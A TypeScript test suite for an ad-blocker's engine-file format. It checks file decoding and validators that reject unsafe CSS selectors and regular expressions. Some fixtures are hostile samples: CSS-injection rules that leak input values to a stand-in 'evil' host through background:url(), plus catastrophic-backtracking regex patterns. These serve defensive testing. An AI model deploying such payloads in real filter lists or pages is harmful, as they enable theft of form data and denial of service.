import { FiltersEngine, Request } from '@ghostery/adblocker'
import { describe, expect, it } from 'vitest'
import {
  buildEngine,
  currentEngineVersion,
  decodeEngineFile,
  encodeEngineFile,
  engineIsSafe,
  isSafeRegexSource,
  isSafeSelector,
  MAX_REGEX_FILTERS,
  MAX_REGEX_LENGTH,
  MAX_SELECTOR_LENGTH,
  type EngineMeta,
} from './engine-file'

const META: EngineMeta = {
  format: 1,
  engineVersion: currentEngineVersion(),
  source: 'downloaded',
  lists: [
    { id: 'easylist', version: '202612020219' },
    { id: 'easyprivacy', version: '202612020212' },
  ],
  listsFetchedAt: 1_700_000_000_000,
}

const engineBytes = () => buildEngine(['||ads.example^', '##.ad-banner']).serialize()

describe('engine files (D-095)', () => {
  it('round-trips metadata and a working engine, whatever the meta length', () => {
    for (const lists of [META.lists, [{ id: 'a', version: '1' }]]) {
      const decoded = decodeEngineFile(encodeEngineFile({ ...META, lists }, engineBytes()))
      expect(decoded?.meta).toEqual({ ...META, lists })
      // Deserializing needs a 4-byte aligned copy, which decode makes.
      if (decoded === null) throw new Error('not decoded')
      const engine = FiltersEngine.deserialize(decoded.engine)
      const request = Request.fromRawDetails({
        url: 'https://ads.example/x.js',
        sourceUrl: 'https://site.example/',
        type: 'script',
      })
      expect(engine.match(request).match).toBe(true)
    }
  })

  it('refuses files that are not engine files, or of another engine version', () => {
    const good = encodeEngineFile(META, engineBytes())
    expect(decodeEngineFile(new Uint8Array(4))).toBeNull()
    expect(decodeEngineFile(new TextEncoder().encode('[Adblock Plus 2.0]\n||x^'))).toBeNull()
    const badMagic = good.slice()
    badMagic[0] = 0
    expect(decodeEngineFile(badMagic)).toBeNull()
    expect(
      decodeEngineFile(
        encodeEngineFile({ ...META, engineVersion: META.engineVersion + 1 }, engineBytes()),
      ),
    ).toBeNull()
    // Metadata that does not parse, or lies about its length.
    const longMeta = good.slice()
    new DataView(longMeta.buffer).setUint32(8, good.length, true)
    expect(decodeEngineFile(longMeta)).toBeNull()
    const garbled = good.slice()
    garbled[12] = 0x7b
    garbled[13] = 0x7b
    expect(decodeEngineFile(garbled)).toBeNull()
    for (const meta of [
      { ...META, source: 'elsewhere' },
      { ...META, format: 2 },
      { ...META, listsFetchedAt: 'yesterday' },
      { ...META, lists: [{ id: 1, version: '1' }] },
    ]) {
      expect(
        decodeEngineFile(encodeEngineFile(meta as unknown as EngineMeta, engineBytes())),
      ).toBeNull()
    }
  })

  it('leaves a damaged engine to the checksum FiltersEngine verifies', () => {
    const file = encodeEngineFile(META, engineBytes())
    const last = file.length - 10
    file[last] = (file[last] ?? 0) ^ 0xff
    const decoded = decodeEngineFile(file)
    if (decoded === null) throw new Error('not decoded')
    expect(() => FiltersEngine.deserialize(decoded.engine)).toThrow()
  })
})

/** The review's hostile rules (D-098): CSS injection through `:style()` and a selector. */
const HOSTILE_STYLE_RULE =
  'example.com##body:style(color:red } input[value^="a"]{background:url(https://evil/a)} x{y:z)'
const HOSTILE_SELECTOR_RULE = 'example.com##a{} input[value^=b]{background:url(https://evil/b)} b'

describe('what lists may put into an engine (D-098)', () => {
  it.each([
    '.ad',
    '#banner > div[data-x="a{b}c;@d\\e"]',
    'div:has(> a[href*="/ads/"])',
    "a[title='x, y']",
    'ul > li:nth-child(2n+1):not(.keep)',
  ])('keeps the selector %s', (selector) => {
    expect(isSafeSelector(selector)).toBe(selector.includes('\\') ? false : true)
  })

  it.each([
    'a{} input[value^=b]{background:url(https://evil/b)} b',
    'body:style(color:red } input[value^="a"]{background:url(https://evil/a)} x{y:z)',
    '.a;.b',
    '@import url(x)',
    '.a /* comment */',
    '.a\\{',
    '.a\n.b',
    '.a <!-- x',
    '.a --> x',
    'div[title="open',
    'div[x=1',
    'div:not(.a',
    'div:not(.a])',
    '',
    'a'.repeat(MAX_SELECTOR_LENGTH + 1),
  ])('refuses the selector %j', (selector) => {
    expect(isSafeSelector(selector)).toBe(false)
  })

  it.each([
    '^https?:\\/\\/[a-z0-9.-]+\\.example\\/ads\\/',
    '(?:www\\.)?tracker\\.example\\/[0-9]{3,}',
    '\\/(banner|popup)\\.js$',
    '[(+*]',
  ])('keeps the regular expression %s', (source) => {
    expect(isSafeRegexSource(source)).toBe(true)
  })

  it.each([
    '(a+)+$',
    '(a*)*b',
    '(a|aa)*$',
    '(?:x|y)+z',
    '(\\w+)\\1',
    '(?<n>a)\\k<n>',
    '((ab)*c)+',
    '(a?){20}',
    '(a',
    'a)',
    '[a',
    'a'.repeat(MAX_REGEX_LENGTH + 1),
  ])('refuses the regular expression %s', (source) => {
    expect(isSafeRegexSource(source)).toBe(false)
  })

  it('builds engines without unsafe rules, custom styles or scriptlets', () => {
    const rules = [
      HOSTILE_STYLE_RULE,
      HOSTILE_SELECTOR_RULE,
      'example.com##.banner:style(display: block !important)',
      'example.com##+js(set-constant, x, 1)',
      'example.com##.gone:remove()',
      'example.com##.fine',
      '/(a+)+$/$script',
      '/^https:\\/\\/ads\\.example\\//$script',
    ]
    const engine = buildEngine([rules.join('\n')])
    const { networkFilters, cosmeticFilters } = engine.getFilters()
    expect(cosmeticFilters.map((filter) => filter.getSelector())).toEqual(['.fine'])
    expect(networkFilters.map((filter) => filter.getFilter())).toEqual([
      '/^https:\\/\\/ads\\.example\\//',
    ])
    expect(engineIsSafe(engine)).toBe(true)
    // An engine built without that filtering (as a compromised parser could) is caught.
    expect(engineIsSafe(FiltersEngine.parse(rules.join('\n')))).toBe(false)
    expect(engineIsSafe(FiltersEngine.parse('/(a+)+$/$script'))).toBe(false)
  })

  it('keeps at most MAX_REGEX_FILTERS regular expressions', () => {
    const many = Array.from(
      { length: MAX_REGEX_FILTERS + 5 },
      (_, i) => `/^https:\\/\\/r${String(i)}\\.example\\//`,
    )
    const { networkFilters } = buildEngine([many.join('\n')]).getFilters()
    expect(networkFilters).toHaveLength(MAX_REGEX_FILTERS)
  })
})
